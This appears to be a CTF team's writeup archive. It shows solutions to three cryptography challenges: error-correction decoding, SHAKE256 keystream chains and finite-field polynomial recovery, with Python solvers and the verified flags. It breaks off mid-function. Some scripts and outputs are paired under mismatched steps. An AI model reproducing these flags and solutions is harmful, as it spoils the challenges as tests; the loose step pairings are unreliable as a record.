# Team NotSoSad — Bypass CTF 2026–27 Complete Writeup Archive

- **Team:** NotSoSad
- **Event:** Bypass CTF 2026–27
- **Unique Challenges Solved:** 73
- **Total Points:** 12080 pts (12100 gross − 20 hint deduction)
- **Final Rank:** #72

---

## Cryptography

### Cordyceps Transmission

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> A terminal recovered from an abandoned Cordyceps research site contains fragments of a Firefly dispatch that never reached its destination. The communication channel suffered repeated failures, leaving damaged symbols and incomplete records throughout the transmission.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/cordyceps%20transmission)

## Triage & Core Vulnerability Summary
`Cordyceps_Transmission.dat` is a two-layer error-correction and cryptographic-chaining container: 1. **Outer `SPC9` container:** An ASCII/JSON metadata header describing 11 distinct error-correcting / channel-coding records whose concatenated decoded bytes form a hex token. That token derives a key stream (`SHA256` + `HMAC-SHA256` counter mode) used to XOR-decrypt and `zlib`-decompress an embedded 109,567-byte JSON archive. 2. **Inner 20-stage chained archive:** Eight corrupted/erased polynomial evaluation blocks over F_257 yield a 57-byte initial dispatch string.

Running `file` and inspecting the leading bytes of `media_1798292312106_925c7f3f.dat` revealed a custom binary format beginning with the magic bytes `SPC9` followed by a 4-byte little-endian unsigned integer (`8482`) and an 8,482-byte JSON document, with 84,260 bytes of binary ciphertext immediately following: The JSON header declared: - `format`: `"Spore laboratory channel tape 9"` - `title`: `"Cordyceps Transmission"` - `records`: 11 records with self-contained decoding specifications - `serialization`: Decode each record in order, concatenate raw bytes, and encode as lowercase hex ASCII...

**Core Mechanism:** Every layer in the challenge pairs a damaged/corrupted observation set with exact integrity verification (distance bounds, CRC-32, SHA-256, or exact fault counts): - **Outer layer:** Linear block codes (Extended Hamming, BCH-like cyclic, Binary Golay, first-order Reed–Muller, unstructured linear code) are decoded by exact nearest-codeword Hamming distance over their codebooks. The convolutional stream is decoded with Viterbi dynamic programming (zero initial state, two zero tail bits, lexicographic tie-break).

## Chronological Investigation & Execution
### Step 1: Inspect the uploaded binary file
Checked file size, type, and leading bytes to identify the container structure. This revealed the `SPC9` magic header and embedded JSON metadata describing the 11 records and archive decryption scheme.

```bash
ls -la media_1798292312106_925c7f3f.dat && file media_1798292312106_925c7f3f.dat && head -c 2000 media_1798292312106_925c7f3f.dat
```

- Screenshot: Binary Inspection (`./evidence/cordyceps-transmission/01-binary-inspection.png`)

### Step 2: Parse the `SPC9` header and decode all 11 outer records (`solve_tape.py`)
Implemented decoders for all 11 outer record types, derived the lowercase hex token, decrypted the trailing 84,260-byte ciphertext using `HMAC-SHA256` counter-mode XOR, and inflated the `zlib` payload into `recovered_payload.bin`. Relevant output:

```bash
python3 solve_tape.py
```

*Output (Step Output):*
```text
[0: Extended Hamming] OK: 9 bytes, max_d=1, dists=[1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1]
   [1: BCH-like cyclic] OK: 9 bytes, max_d=2, dists=[1, 1, 1, 1, 2, 1, 2, 1, 1, 2, 1]
   [2: Binary Golay] OK: 9 bytes, max_d=3, dists=[3, 2, 2, 3, 1, 3]
   [3: Reed Muller] OK: 9 bytes, max_d=7, dists=[5, 6, 5, 4, 5, 7, 4, 2, 1, 1, 6, 2]
   [4: Unstructured linear] OK: 9 bytes, max_d=3, dists=[2, 2, 3, 3, 2, 2, 1, 1]
   [5: Convolutional] OK: 18 bytes, cost=7, steps=146
   [6: F257] n=27, k=14, t=5, required>= 24
   [6: F257] OK: 14 bytes, errs=5
   [7: Quaternary majority] OK: 12 bytes, max_diff=2
   [8: Product parity tiles] OK: 12 bytes, flips=[(1, 1), (0, 0), (1, 2), (2, 3), (2, 0), (3, 3)]
   [9: Canonical prefix] OK: 12 bytes
   [10: Punctured parity] OK: 16 bytes

   Recovered 129 bytes total.
   Token: 1e0c6282174bf2487dbecff6bda7a8f1a667dcb8376a0231f5b236fd5500d26c8d2115560c9c2b897be02f8a93626c09b52f02e4d4509a016f0986cb094be7e315b18e8725264b5c71c5126792f01631e13548243f7528bef97a705bba559331ee3d12adf75360868b11f3887f559a7e409314e6efd0bb97e70f9ecdb95ea95272
   Decompressed size: 109567 (expected 109567)
   SHA256: 8ab3dcc5c6620ac22b1a7fd756e170e586fa17bc1f6ab835d7c7678522a2270a
   Match : True
   Saved to: recovered_payload.bin
```

- Screenshot: Container Metadata (`./evidence/cordyceps-transmission/02-container-metadata.png`)

### Step 3: Recover the initial dispatch and decrypt Folio 1 (`inspect_stage1.py`)
Inspected `recovered_payload.bin` (JSON, edition 4, 20 stages, domain `"SC"`). Filtered out `null` erasures from each of the 8 evaluation blocks over F_257, solved each degree-≤ 7 polynomial with 5 errors via Berlekamp–Welch, concatenated the coefficients, and trimmed to `dispatch_bytes = 57`. Relevant output:

```bash
python3 inspect_stage1.py
```

*Output (Step Output):*
```text
Dispatch (57 bytes): b'DISPATCH-A836A0D8EB07744711BE21F4D29E8EC2E191732CFEA89A7B'
   CRC32: 3267155675 (expected 3267155675), match=True
```

- Screenshot: Channel Coding Records (`./evidence/cordyceps-transmission/03-channel-coding-records.png`)

### Step 4: Iteratively solve Folios 1 through 19 (`solve_folios.py`)
Built an incremental runner `solve_folios.py` that decrypts each stage using `SHAKE256("SC" || uint32be(seq) || prev_text)` + `zlib`, executes registered solvers for the folio's two cryptograms, joins their canonical answers with `\n`, and stops whenever it encounters an unimplemented record type so its specification can be inspected and...

*Script (`recover_flag.py`):*
```python
import json
import base64
import hashlib
import struct
import zlib

data = json.load(open("recovered_payload.json"))

def decrypt_stage(seq, previous):
    ciphertext = base64.b64decode(
        data["archive"][seq - 1]
    )

    domain = data["configuration"]["domain"]

    seed = (
        domain.encode("ascii")
        + struct.pack(">I", seq)
        + previous.encode("utf-8")
    )

    stream = hashlib.shake_256(seed).digest(
        len(ciphertext)
    )

    compressed = bytes(
        a ^ b for a, b in zip(ciphertext, stream)
    )

    return zlib.decompress(compressed).decode("utf-8")


# Recovered dispatch
dispatch = (
    "DISPATCH-A836A0D8EB077447"
    "11BE21F4D29E8EC2E191732CFEA89A7B"
)

# Inspect the first decrypted folio
folio = json.loads(decrypt_stage(1, dispatch))

print("[+] Stage 1 decrypted successfully")
print(json.dumps(folio, indent=2)[:500])

# Canonical answers recovered from Folio 19
answer_0 = (
    "56199,8267,13338,35950,47358,"
    "39667,58460,35393,21132,36892,"
    "25112,24605"
)

answer_1 = "1604938689835"

previous = answer_0 + "\n" + answer_1

flag = decrypt_stage(20, previous)

print()
print("[+] Folio 19 canonical answers:")
print(answer_0)
print(answer_1)
print()
print("[+] Stage 20 decrypted successfully")
print("[+] FLAG:", flag)
```

*Output (Terminal Output 1):*
```text
Total len: 92750
Header repr: b'SPC9"!\x00\x00{"format'
Header len: 8482
Rest len: 84260
Rest head: c92d2f3b63721a2ff55ab2acf5739d8bd6e711aa49d921fbdd13f13146a3cb6c...
```

- Screenshot: Archive Decryption (`./evidence/cordyceps-transmission/04-archive-decryption.png`)

### Step 5: Run the complete solver chain to decrypt Stage 20
Key output lines (Folio 1–19 verified, terminal Stage 20 decrypted):

```bash
python3 solve_folios.py
```

*Output (Step Output):*
```text
=== Folio 1 (seq 1): ['Projective Alphabet', 'Interaction Ghost'] ===
     [0] Projective Alphabet -> RUXCFG43E7RZ92MSBJMTYTK8VQQBRS4F
     [1] Interaction Ghost -> 3,5|3,9,11,-1,12,6,-1,5|I00,I02,I04,I08,I13,I14,I17,I20,I23,I29,I38,I39,I40,I42
   ...
   === Folio 19 (seq 19): ['Numbered Shares', 'Mixed Radix'] ===
     [0] Numbered Shares -> 56199,8267,13338,35950,47358,39667,58460,35393,21132,36892,25112,24605
     [1] Mixed Radix -> 1604938689835

   *** STAGE 20 TERMINAL FLAG: BYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35} ***
```

- Screenshot: Dispatch Verification (`./evidence/cordyceps-transmission/05-dispatch-verification.png`)
- Screenshot: Final Flag (`./evidence/cordyceps-transmission/06-final-flag.png`)

## Verified Flag
```text
BYPASS_CTF{4_wh15p3r_5urv1v3d_7h3_5p0r35}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered Cordyceps Transmission.

---

### Ferrite Cathedral

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 250
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> **Ferrite Cathedral** (250 pts) Beneath an abandoned hospital lies the sealed transcript of a forgotten Firefly experiment. Its researchers never returned.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/ferrite%20cathedral)

## Triage & Core Vulnerability Summary
`Ferrite_Cathedral.json` encodes an initial noisy polynomial-based dispatch recovery problem followed by a 61-entry sequential cryptographic archive. Each archive entry is decrypted by XORing its hex-encoded ciphertext with a `SHAKE256` keystream keyed by the domain string `"FC"`, the 1-based big-endian 32-bit sequence number, and the UTF-8 canonical answer from the previous stage, then inflating the result with `zlib`. Entries 1 through 60 are JSON folios, each containing two independent cryptograms/puzzles (120 total instances across 74 distinct record types).

Extracting `Ferrite_Cathedral.zip` yielded `Ferrite_Cathedral.json` with the following top-level structure: - `instrument`: `'FC9'` - `bench_format`: `'a,b,c,(ab+c) mod p'` (`bench`: 18 rows) - `degree`: `9` - `calibration_format`: `'x,tag,y,export'` - `sample_format`: `'tag,export(sum),export(product)'` - `packing`: `'u16be coefficients; u16be length, data, crc32be, padding'` - `streams`: 2 streams, each with 13 `calibration` rows and 44 `samples` rows - `archive`: dictionary with `control` metadata and 61 hex-encoded `entries` The `archive.control` metadata specified the exact chaining...

**Core Mechanism:** 1. **Stage 0 (Initial Dispatch Recovery):** - Computing the global GCD of `a*b + c - r` across all 18 `bench` rows returned `1` because 3 of the 18 rows are corrupted. Taking pairwise GCDs immediately revealed the true prime modulus `p = 65539` (53 matching pairs), with rows `0`, `6`, and `12` as mismatches.

## Chronological Investigation & Execution
### Step 1: Extract the archive
Output:

```bash
ls -la && mkdir -p "Ferrite_Cathedral" && unzip -l "uploaded_media_1798379781774.zip" && unzip -o "uploaded_media_1798379781774.zip" -d "Ferrite_Cathedral" && ls -la "Ferrite_Cathedral"
```

*Output (Step Output):*
```text
inflating: Ferrite_Cathedral/Ferrite_Cathedral.json
```

- Screenshot: File Inspection (`./evidence/ferrite-cathedral/01-file-inspection.png`)

### Step 2: Inspect the JSON structure and `archive.control` metadata
Confirmed 18 `bench` rows, `degree: 9`, 2 `streams`, and 61 hex-encoded `archive.entries`.

*Script (`recover_flag.py`):*
```python
import json
import hashlib
import struct
import zlib

data = json.load(open("Ferrite_Cathedral.json"))
cache = json.load(open("cache.json"))

seq = 61
previous = cache["60"]

ct = bytes.fromhex(
    data["archive"]["entries"][seq-1]
)

seed = (
    b"FC"
    + struct.pack(">I",seq)
    + previous.encode("utf-8")
)

ks = hashlib.shake_256(seed).digest(len(ct))
pt = bytes(a^b for a,b in zip(ct,ks))

flag = zlib.decompress(pt).decode("utf-8")

assert flag.startswith("BYPASS_CTF{")
assert flag.endswith("}")

print("[+] Domain: FC")
print("[+] Terminal entry:",seq)
print("[+] SHAKE256 keystream generated")
print("[+] XOR decryption successful")
print("[+] Zlib decompression successful")
print("\nFLAG:",flag)
```

*Output (Terminal Output 1):*
```text
inflating: Ferrite_Cathedral/Ferrite_Cathedral.json
```

- Screenshot: Archive Structure (`./evidence/ferrite-cathedral/02-archive-structure.png`)

### Step 3: Recover `p` via pairwise GCDs of `bench` rows
- Global GCD gave `1` due to corrupted rows. - Pairwise GCDs identified `p = 65539` with 53 pairs; rows `0`, `6`, and `12` were mismatches and the other 15 rows satisfied `(a*b + c) % 65539 == r`.

*Script (`recover_modulus.py`):*
```python
import json
from math import gcd
from functools import reduce
from itertools import combinations
from collections import Counter

data = json.load(open("Ferrite_Cathedral.json"))
bench = data["bench"]

values = [a*b+c-r for a,b,c,r in bench]

print("[+] Bench records:", len(bench))
print("[+] Global GCD:", reduce(gcd, values))

counts = Counter(
    gcd(a, b) for a, b in combinations(values, 2)
)

print("\n[+] Most frequent pairwise GCDs:")
for value, count in counts.most_common(5):
    print(f"    {value}: {count} pairs")

p = counts.most_common(1)[0][0]

bad = [
    i for i, (a,b,c,r) in enumerate(bench)
    if (a*b+c) % p != r
]

print("\n[+] Recovered modulus:", p)
print("[+] Corrupted rows:", bad)
print("[+] Valid rows:", len(bench)-len(bad))

with open("modulus.txt", "w") as f:
    f.write(str(p))
```

- Screenshot: Modulus Recovery (`./evidence/ferrite-cathedral/03-modulus-recovery.png`)

### Step 4: Recover stream affine parameters and degree-9 polynomials, then unpack the dispatch
- Stream 0: `alpha=11, beta=27789`, `tag=(6219*x + 27104) mod 65539`, 40/44 valid quadratic roots, polynomials: - `f0 = [57, 17481, 21328, 16724, 17224, 11570, 13636, 12358, 17464, 14131]` - `g0 = [13378, 17971, 16950, 13360, 14645, 12343, 13360, 13104, 13367, 16952]` (`37/37` matches) - Stream 1: `alpha=60153, beta=41719`, `tag=(54048*x...

*Script (`recover_dispatch.py`):*
```python
import json
import struct
import zlib
from itertools import permutations

data = json.load(open("Ferrite_Cathedral.json"))
calibration = json.load(open("calibration.json"))
p = int(open("modulus.txt").read())

# Coefficients recovered during the original solve
polynomials = [
    [
        [57,17481,21328,16724,17224,
         11570,13636,12358,17464,14131],

        [13378,17971,16950,13360,14645,
         12343,13360,13104,13367,16952]
    ],
    [
        [57072,24476,2694,574,25408,
         19218,59882,2218,17740,626],

        [13112,17222,14644,14145,16697,
         14386,13111,16707,12358,13050]
    ]
]

def evaluate(coeffs,x):
    return sum(
        c*pow(x,i,p)
        for i,c in enumerate(coeffs)
    ) % p

chunks = []

for i,stream in enumerate(data["streams"]):
    params = calibration[i]

    alpha = params["alpha"]
    beta = params["beta"]
    m = params["m"]
    b = params["b"]

    f,g = polynomials[i]

    valid_roots = 0
    matches = 0

    for tag,es,ep in stream["samples"]:
        x = (tag-b)*pow(m,-1,p) % p

        S = (es-beta)*pow(alpha,-1,p) % p
        Q = (ep-beta)*pow(alpha,-1,p) % p

        disc = (S*S-4*Q) % p
        root = pow(disc,(p+1)//4,p)

        if root*root % p == disc:
            valid_roots += 1

        y1 = evaluate(f,x)
        y2 = evaluate(g,x)

        if (y1+y2)%p == S and y1*y2%p == Q:
            matches += 1

    assert matches == 37

    print(f"[+] Stream {i}")
    print(f"    Valid roots: {valid_roots}/44")
    print(f"    Polynomial matches: {matches}/44")
    print(f"    f = {f}")
    print(f"    g = {g}")

    chunks.extend([
        struct.pack(">10H",*f),
        struct.pack(">10H",*g)
    ])

    print()

valid = []

for order in permutations(range(4)):
    raw = b"".join(chunks[i] for i in order)
    length = int.from_bytes(raw[:2],"big")

    if length > len(raw)-6:
        continue

    dispatch = raw[2:2+length]
    expected = int.from_bytes(
        raw[2+length:6+length],"big"
    )

    actual = zlib.crc32(dispatch)

    if actual == expected and dispatch.startswith(b"DISPATCH-"):
        valid.append((order,dispatch,actual))

assert len(valid) == 1

order,dispatch,crc = valid[0]

print("[+] Valid chunk ordering:",order)
print("[+] Dispatch length:",len(dispatch))
print("[+] CRC32:",crc)
print("[+] CRC32 match: True")
print("[+] Dispatch:",dispatch.decode())

with open("dispatch.txt","w") as f:
    f.write(dispatch.decode())
```

- Screenshot: Affine Calibration (`./evidence/ferrite-cathedral/04-affine-calibration.png`)

### Step 5: Incrementally build and execute `solver.py` across Folios 1–60
Each newly encountered record type was inspected, implemented in `solver.py`, verified against built-in SHA-256/CRC32 digests (where present) and by successful decryption of the next folio, and cached in `cache.json`. - Folios 1–37 introduced all 74 unique record types.

*Script (`recover_calibration.py`):*
```python
import json
from itertools import combinations

data = json.load(open("Ferrite_Cathedral.json"))
p = int(open("modulus.txt").read())

def recover_affine(points):
    best = None

    for (x1,y1), (x2,y2) in combinations(points, 2):
        dx = (x2-x1) % p

        if dx == 0:
            continue

        a = (y2-y1)*pow(dx,-1,p) % p
        b = (y1-a*x1) % p

        if a == 0:
            continue

        matches = sum(
            (a*x+b) % p == y
            for x,y in points
        )

        if best is None or matches > best[2]:
            best = (a,b,matches)

    return best

results = []

for i, stream in enumerate(data["streams"]):
    rows = stream["calibration"]

    alpha,beta,export_matches = recover_affine(
        [(y,e) for x,t,y,e in rows]
    )

    m,b,tag_matches = recover_affine(
        [(x,t) for x,t,y,e in rows]
    )

    print(f"[+] Stream {i}")
    print(f"    alpha = {alpha}")
    print(f"    beta  = {beta}")
    print(f"    Export matches: {export_matches}/{len(rows)}")
    print(f"    m = {m}")
    print(f"    b = {b}")
    print(f"    Tag matches: {tag_matches}/{len(rows)}")
    print()

    results.append({
        "alpha":alpha,
        "beta":beta,
        "m":m,
        "b":b
    })

with open("calibration.json","w") as f:
    json.dump(results,f,indent=2)

print("[+] Saved calibration.json")
```

- Screenshot: Dispatch Recovery (`./evidence/ferrite-cathedral/05-dispatch-recovery.png`)

### Step 6: Decrypt Entry 61 (terminal flag)
Output:

```bash
python3 -c '
   import json, hashlib, struct, zlib
   with open("Ferrite_Cathedral/Ferrite_Cathedral.json") as f: data = json.load(f)
   with open("Ferrite_Cathedral/cache.json") as f: cache = json.load(f)
   ct = bytes.fromhex(data["archive"]["entries"][60])
   ks = hashlib.shake_256(b"FC" + struct.pack(">I", 61) + cache["60"].encode("utf-8")).digest(len(ct))
   pt = bytes(a ^ b for a, b in zip(ct, ks))
   flag = zlib.decompress(pt).decode("utf-8")
   print("FLAG:", flag)
   '
```

*Output (Step Output):*
```text
FLAG: BYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}
```

- Screenshot: First Folio (`./evidence/ferrite-cathedral/06-first-folio.png`)
- Screenshot: Chain Verification (`./evidence/ferrite-cathedral/07-chain-verification.png`)

## Verified Flag
```text
BYPASS_CTF{ferrite_cathedral_37dce52831380bc71f42511bdab8c12c}
```

## Takeaway
Deterministic verification across all Cryptography stages recovered Ferrite Cathedral.

---

### Firefly Archive

- **Team:** NotSoSad
- **Category:** Cryptography
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** RSA, GF(2) / Linear Algebra, ELF / Binary RE

## Challenge Description
> 200 Deep inside an abandoned FEDRA research facility, the Fireflies discovered two encrypted archives documenting the same Cordyceps mutation. Something changed between the recordings. Hidden within their disagreement lies the last surviving secret.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Cryptography/firefly%20archive)

## Triage & Core Vulnerability Summary
The challenge publishes two moment archives (`vellum` and `glass`) derived from a Galois-invariant configuration of 21 2-jets over K = F_p[i], where p = 2^31 - 1 = 2147483647. Both archives share the same underlying 21 intersection points and first-order slopes, but differ in their second-order curvatures (`curve_a` vs. `curve_b`). Before encoding `glass`, a secret F_p-rational quadratic Cremona transformation T = L circ Q circ R is applied to its 2-jets. The objective is to: 1. Recover all 21 2-jets (x, y, textslope, textcurve) from both `vellum` and `glass`. 2.

Inspection of `firefly-archive.zip` and its extracted files revealed: 1. **Field and parameters (`jet_spec.py`):** - Prime p = 2147483647 = 2^31 - 1 ≡ 3 pmod 4, so K = F_p[i] with i^2 = -1 is the quadratic extension field F_p^2. - `DEGREE = 25`, `LINES = 7`, `POINTS = 7 * 6 // 2 = 21`. - Note: The docstring of `key_for` mentions `"all 15 intersections"`, whereas the actual constant in `jet_spec.py` is `POINTS = 21`. 2. **Underlying geometry (`challenge.py:geometry`):** - 7 lines in the plane: 3 complex-conjugate pairs over K and 1 rational line over F_p.

**Core Mechanism:** 1. **Jet recovery via Catalecticant (Hankel) matrices:** Because Lambda vanishes on the ideal I_Z of the length-63 fat-jet scheme Z = bigcup_j=1^21 mathcalJ_j, the Catalecticant matrix H_d_1, d_2[m_1, m_2] = Lambda(m_1 m_2) for d_1 + d_2 ≤ 25 has rank at most 63. Choosing d_1 = 11 (binom132 = 78 rows) and d_2 = 12 (binom142 = 91 columns) gives d_1 + d_2 + 1 = 24 ≤ 25 and yields exact rank 63 for both archives.

## Chronological Investigation & Execution
### Step 1: Inspect workspace and extract the archive
Output confirmed the three files (`challenge.py`, `jet_spec.py`, `instance.json`), which were extracted to `scratch/firefly/`:

*Script (`jet_spec.py`):*
```python
"""Public arithmetic and flag serialization for Palimpsest: The Jet Switch."""

from dataclasses import dataclass
import hashlib
import hmac
import struct

P = 2147483647
DEGREE = 25
LINES = 7
POINTS = LINES*(LINES-1)//2


@dataclass(frozen=True, slots=True)
class K:
    """a + b*i in F_p[i], where i*i = -1."""
    a: int = 0
    b: int = 0

    def __post_init__(self):
        object.__setattr__(self, 'a', self.a % P)
        object.__setattr__(self, 'b', self.b % P)

    @staticmethod
    def coerce(value):
        return value if isinstance(value, K) else K(value)

    def __bool__(self):
        return bool(self.a or self.b)

    def __add__(self, other):
        other = self.coerce(other)
        return K(self.a+other.a, self.b+other.b)

    __radd__ = __add__

    def __neg__(self):
        return K(-self.a, -self.b)

    def __sub__(self, other):
        other = self.coerce(other)
        return K(self.a-other.a, self.b-other.b)

    def __rsub__(self, other):
        return self.coerce(other)-self

    def __mul__(self, other):
        other = self.coerce(other)
        return K(self.a*other.a-self.b*other.b, self.a*other.b+self.b*other.a)

    __rmul__ = __mul__

    def conjugate(self):
        return K(self.a, -self.b)

    def inverse(self):
        norm_inverse = pow((self.a*self.a+self.b*self.b) % P, -1, P)
        return K(self.a*norm_inverse, -self.b*norm_inverse)

    def __truediv__(self, other):
        return self*self.coerce(other).inverse()

    def __rtruediv__(self, other):
        return self.coerce(other)*self.inverse()

    def __pow__(self, power):
        if power < 0:
            return self.inverse()**(-power)
        result = K(1)
        base = self
        while power:
            if power & 1:
                result *= base
            base *= base
            power >>= 1
        return result

    def pair(self):
        return self.a, self.b


def key_for(records):
    """records: (x,y,curvature_B_in_A-curvature_A) for all 15 intersections."""
    ordered = sorted(records, key=lambda row: (row[0].pair(), row[1].pair()))
    raw = b''.join(struct.pack('>II', *value.pair()) for row in ordered for value in row)
    return hashlib.sha256(b'jet-switch/v1/key/' + raw).digest()


def seal(flag, records):
    key = key_for(records)
    pad = hashlib.shake_256(b'jet-switch/v1/pad/' + key).digest(len(flag))
    ciphertext = bytes(a ^ b for a, b in zip(flag, pad))
    mac = hmac.digest(key, b'jet-switch/v1/mac/' + ciphertext, 'sha256')
    return {'ciphertext': ciphertext.hex(), 'mac': mac.hex()}
```

- Screenshot: Archive Inspection (`./evidence/firefly-archive/01-archive-inspection.png`)

### Step 2: Check available Python environment
Output:

```bash
python3 --version && python3 -c "import numpy; print('numpy', numpy.__version__)" && which sage || true
```

*Output (Step Output):*
```text
Python 3.14.10
   numpy 2.4.6
```

- Screenshot: Instance Structure (`./evidence/firefly-archive/02-instance-structure.png`)

### Step 3: Extract all 21 2-jets from both `vellum` and `glass` (`extract_jets.py`)
We built `extract_jets.py` to unscale the moments, form the 78 × 91 Catalecticant matrix H_11,12, compute M_x and M_y, factor the square-free characteristic polynomial of M_x via Cantor-Zassenhaus, and extract (y_j, s_j, c_j) from each 3D generalized eigenspace (asserting exact agreement on tv and t^2 v). Output (duration: 30s):

*Script (`extract_jets.py`):*
```python
import json
import math
import random
from pathlib import Path
from jet_spec import K, P, DEGREE, POINTS

ZERO = K(0)
ONE = K(1)

def load_moments(entries):
    moments = {}
    for a, b, c in entries:
        scale = (math.comb(DEGREE, a) * math.comb(DEGREE - a, b)) % P
        moments[(a, b)] = (c * pow(scale, -1, P)) % P
    return moments

def monomials_upto(d):
    return [(a, b) for s in range(d + 1) for a in range(s + 1) for b in [s - a]]

def mat_rank_and_pivots_mod_p(mat):
    """Gaussian elimination mod P. Returns (rank, pivot_cols)."""
    nrows = len(mat)
    ncols = len(mat[0])
    A = [row[:] for row in mat]
    pivots = []
    r = 0
    for c in range(ncols):
        piv = None
        for i in range(r, nrows):
            if A[i][c] != 0:
                piv = i
                break
        if piv is None:
            continue
        A[r], A[piv] = A[piv], A[r]
        inv = pow(A[r][c], -1, P)
        row_r = A[r]
        for j in range(c, ncols):
            row_r[j] = (row_r[j] * inv) % P
        for i in range(r + 1, nrows):
            factor = A[i][c]
            if factor != 0:
                row_i = A[i]
                for j in range(c, ncols):
                    row_i[j] = (row_i[j] - factor * row_r[j]) % P
        pivots.append(c)
        r += 1
        if r == nrows:
            break
    return r, pivots

def mat_inv_mod_p(mat):
    n = len(mat)
    A = [mat[i][:] + [1 if i == j else 0 for j in range(n)] for i in range(n)]
    for c in range(n):
        piv = None
        for i in range(c, n):
            if A[i][c] != 0:
                piv = i
                break
        if piv is None:
            raise ValueError("Singular matrix")
        A[c], A[piv] = A[piv], A[c]
        inv = pow(A[c][c], -1, P)
        row_c = A[c]
        for j in range(c, 2 * n):
            row_c[j] = (row_c[j] * inv) % P
        for i in range(n):
            if i != c and A[i][c] != 0:
                factor = A[i][c]
                row_i = A[i]
                for j in range(c, 2 * n):
                    row_i[j] = (row_i[j] - factor * row_c[j]) % P
    return [row[n:] for row in A]

def mat_mul_mod_p(A, B):
    m, k, n = len(A), len(B), len(B[0])
    C = [[0] * n for _ in range(m)]
    for i in range(m):
        Ai = A[i]
        Ci = C[i]
        for t in range(k):
            ait = Ai[t]
            if ait:
                Bt = B[t]
                for j in range(n):
                    Ci[j] = (Ci[j] + ait * Bt[j]) % P
    return C

def get_multiplication_matrices(moments, d1=11, d2=12):
    row_mons = monomials_upto(d1)
    col_mons = monomials_upto(d2)
    H = [[moments[(a1 + a2, b1 + b2)] for a2, b2 in col_mons] for a1, b1 in row_mons]
    rank, piv_cols = mat_rank_and_pivots_mod_p(H)
    print(f"  d1={d1}, d2={d2}: shape=({len(row_mons)}, {len(col_mons)}), rank={rank}")
    assert rank == 3 * POINTS, f"Expected rank {3*POINTS}, got {rank}"

    # Transpose to find pivot rows among row_mons
    Ht = [[H[i][j] for i in range(len(row_mons))] for j in piv_cols]
    rank2, piv_rows = mat_rank_and_pivots_mod_p(Ht)
    assert rank2 == rank

    # Basis monomials for columns and rows
    C = [col_mons[j] for j in piv_cols]
    R = [row_mons[i] for i in piv_rows]
    assert max(a + b for a, b in R) + max(a + b for a, b in C) + 1 <= DEGREE

    H_RC = [[moments[(a1 + a2, b1 + b2)] for a2, b2 in C] for a1, b1 in R]
    H_RC_inv = mat_inv_mod_p(H_RC)

    H_x = [[moments[(a1 + a2 + 1, b1 + b2)] for a2, b2 in C] for a1, b1 in R]
    H_y = [[moments[(a1 + a2, b1 + b2 + 1)] for a2, b2 in C] for a1, b1 in R]

    Mx = mat_mul_mod_p(H_RC_inv, H_x)
    My = mat_mul_mod_p(H_RC_inv, H_y)
    return Mx, My

# Polynomial arithmetic over F_p
def poly_trim(f):
    while f and f[-1] == 0:
        f.pop()
    return f

def poly_add(a, b):
    n = max(len(a), len(b))
    res = [( (a[i] if i < len(a) else 0) + (b[i] if i < len(b) else 0) ) % P for i in range(n)]
    return poly_trim(res)

def poly_sub(a, b):
    n = max(len(a), len(b))
    res = [( (a[i] if i < len(a) else 0) - (b[i] if i < len(b) else 0) ) % P for i in range(n)]
    return poly_trim(res)

def poly_mul(a, b):
    if not a or not b:
        return []
    res = [0] * (len(a) + len(b) - 1)
    for i, ai in enumerate(a):
        if ai:
            for j, bj in enumerate(b):
                res[i + j] = (res[i + j] + ai * bj) % P
    return poly_trim(res)

def poly_divmod(a, b):
    a = a[:]
    poly_trim(a)
    b = poly_trim(b[:])
    if len(a) < len(b):
        return [], a
    inv_lead = pow(b[-1], -1, P)
    q = [0] * (len(a) - len(b) + 1)
    for i in range(len(a) - len(b), -1, -1):
        coef = (a[i + len(b) - 1] * inv_lead) % P
        q[i] = coef
        if coef:
            for j, bj in enumerate(b):
                a[i + j] = (a[i + j] - coef * bj) % P
    return poly_trim(q), poly_trim(a)

def poly_gcd(a, b):
    a, b = poly_trim(a[:]), poly_trim(b[:])
    while b:
        _, r = poly_divmod(a, b)
        a, b = b, r
    if a:
        inv = pow(a[-1], -1, P)
        a = [(x * inv) % P for x in a]
    return a

def poly_powmod(base, exp, mod):
    res = [1]
    b = poly_divmod(base, mod)[1]
    while exp > 0:
        if exp & 1:
            res = poly_divmod(poly_mul(res, b), mod)[1]
        b = poly_divmod(poly_mul(b, b), mod)[1]
        exp >>= 1
    return res

def poly_deriv(f):
    return poly_trim([(i * f[i]) % P for i in range(1, len(f))])

def charpoly_mod_p(M):
    """Compute characteristic polynomial via upper Hessenberg reduction mod P."""
    n = len(M)
    H = [row[:] for row in M]
    for k in range(n - 2):
        piv = None
        for i in range(k + 1, n):
            if H[i][k] != 0:
                piv = i
                break
        if piv is None:
            continue
        if piv != k + 1:
            H[k + 1], H[piv] = H[piv], H[k + 1]
            for i in range(n):
                H[i][k + 1], H[i][piv] = H[i][piv], H[i][k + 1]
        inv = pow(H[k + 1][k], -1, P)
        for i in range(k + 2, n):
            f = (H[i][k] * inv) % P
            if f:
                for j in range(k, n):
                    H[i][j] = (H[i][j] - f * H[k + 1][j]) % P
                for j in range(n):
                    H[j][k + 1] = (H[j][k + 1] + f * H[j][i]) % P
    polys = [[1]]
    for k in range(1, n + 1):
        prev = polys[k - 1]
        pk = [0] + prev
        diag = H[k - 1][k - 1]
        for i, c in enumerate(prev):
            pk[i] = (pk[i] - diag * c) % P
        prod = 1
        for i in range(k - 2, -1, -1):
            prod = (prod * H[i + 1][i]) % P
            coeff = (H[i][k - 1] * prod) % P
            if coeff:
                pi = polys[i]
                for j, c in enumerate(pi):
                    pk[j] = (pk[j] - coeff * c) % P
        polys.append(poly_trim(pk))
    return polys[n]

def factor_sf_over_fp(f, rng):
